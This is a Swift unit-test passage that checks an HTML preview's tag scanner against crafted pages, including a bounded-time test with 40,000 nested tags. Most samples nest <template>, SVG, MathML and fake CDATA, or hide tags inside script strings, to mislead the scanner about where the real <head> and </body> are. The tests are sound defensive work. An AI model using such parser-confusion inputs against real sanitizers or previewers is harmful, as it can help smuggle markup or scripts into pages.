        let fake = "<![CDATA[y > </template><html><head>]]>"
        let samples = [
            "<template><svg><template></template></svg><head></template>",
            "<template><svg><template></template>\(fake)</svg></template>",
            "<template><svg><template><g></template></svg><head></template>",
            "<template><svg><template><foreignObject></template>\(fake)</svg></template>",
            "<template><math><template></template>\(fake)</math></template>",
            "<template><svg></body>\(fake)</svg></template>",
            "<template><svg><template><foreignObject><div></template>",
            "<template><svg><template/></template>",
            "<template><svg></p><script>var s = \"</template><head>\";</script></template>",
        ]
        for sample in samples {
            let page = "<!doctype html>\(sample)<html><head></head><body>x</body></html>"
            let head = try XCTUnwrap(page.range(of: "<html><head>", options: .backwards)).upperBound
            XCTAssertEqual(HTMLTagScan(page).head, head, sample)
        }
        // The issue's page: its `</body>` is inside the template, not the
        // place for the page's scripts.
        let inert = "<template><svg><template></template></svg></body></template><plaintext>x"
        XCTAssertNil(HTMLTagScan(inert).bodyClose)
    }

    // A `</template>` an open <div> keeps from closing the SVG's own
    // <template> leaves the stack as it is: a run of them must not search it
    // every time.
    func testHTMLPreview_IgnoredForeignTemplateClosesStayBounded() {
        let count = 40000
        let page = "<svg><template><foreignObject><div>" + String(repeating: "<svg>", count: count) +
            String(repeating: "</template>", count: count)
        XCTAssertNil(HTMLTagScan(page + "<head>").head)
    }

    // #5174 with desktop#2292: without a doctype a table leaves an open <p>
    // open, so the CDATA stays a bogus comment and the script string stays
    // text. With a doctype the table closes the <p>; WebKit follows the spec
    // and reads CDATA at the SVG integration point as text, unlike Electron/
    // Chromium (desktop#2292 uses a bounded validation pass for that platform).
    func testHTMLPreview_QuirksModeTableLeavesParagraphOpen() throws {
        let sample = "<svg><foreignObject><p><table></table><![CDATA[x ><script>var s = \"]]></foreignObject></svg><head>\";</script></foreignObject></svg><html><head></head><body>x</body></html>"
        let tailHead = try XCTUnwrap(sample.range(of: "<html><head>", options: .backwards)).upperBound
        XCTAssertEqual(HTMLTagScan(sample).head, tailHead,
                       "without a doctype the paragraph stays open and the script string stays text")
        let standard = "<!--before--><!doctype html>" + sample
        let firstHead = try XCTUnwrap(standard.range(of: "<head>")).upperBound
        XCTAssertEqual(HTMLTagScan(standard).head, firstHead,
                       "WebKit/spec: the CDATA at the integration point is text, so the head after </svg> is a tag")
        let block = standard.replacingOccurrences(of: "<table></table>", with: "<div></div>")
        let blockHead = try XCTUnwrap(block.range(of: "<head>")).upperBound
        XCTAssertEqual(HTMLTagScan(block).head, blockHead, "WebKit/spec: a div closes the paragraph")
        let blockQuirks = sample.replacingOccurrences(of: "<table></table>", with: "<div></div>")
        let blockQuirksHead = try XCTUnwrap(blockQuirks.range(of: "<head>")).upperBound
        XCTAssertEqual(HTMLTagScan(blockQuirks).head, blockQuirksHead,
                       "WebKit/spec: a div closes the paragraph without a doctype too")
        let page = HTMLPreviewPage.framed(sample, theme: HTMLPreviewTheme(light: true), presentation: .inline)
        guard let realHead = page.range(of: "<html><head>", options: .backwards),
              let viewport = page.range(of: "<meta name=\"viewport\"") else {
            XCTFail(page)
            return
        }
        XCTAssertEqual(viewport.lowerBound, realHead.upperBound, "the prelude follows the real <head>: \(page)")
        XCTAssertTrue(page.hasSuffix("</script></body></html>"), "the height script goes before the real body end: \(page)")
    }
}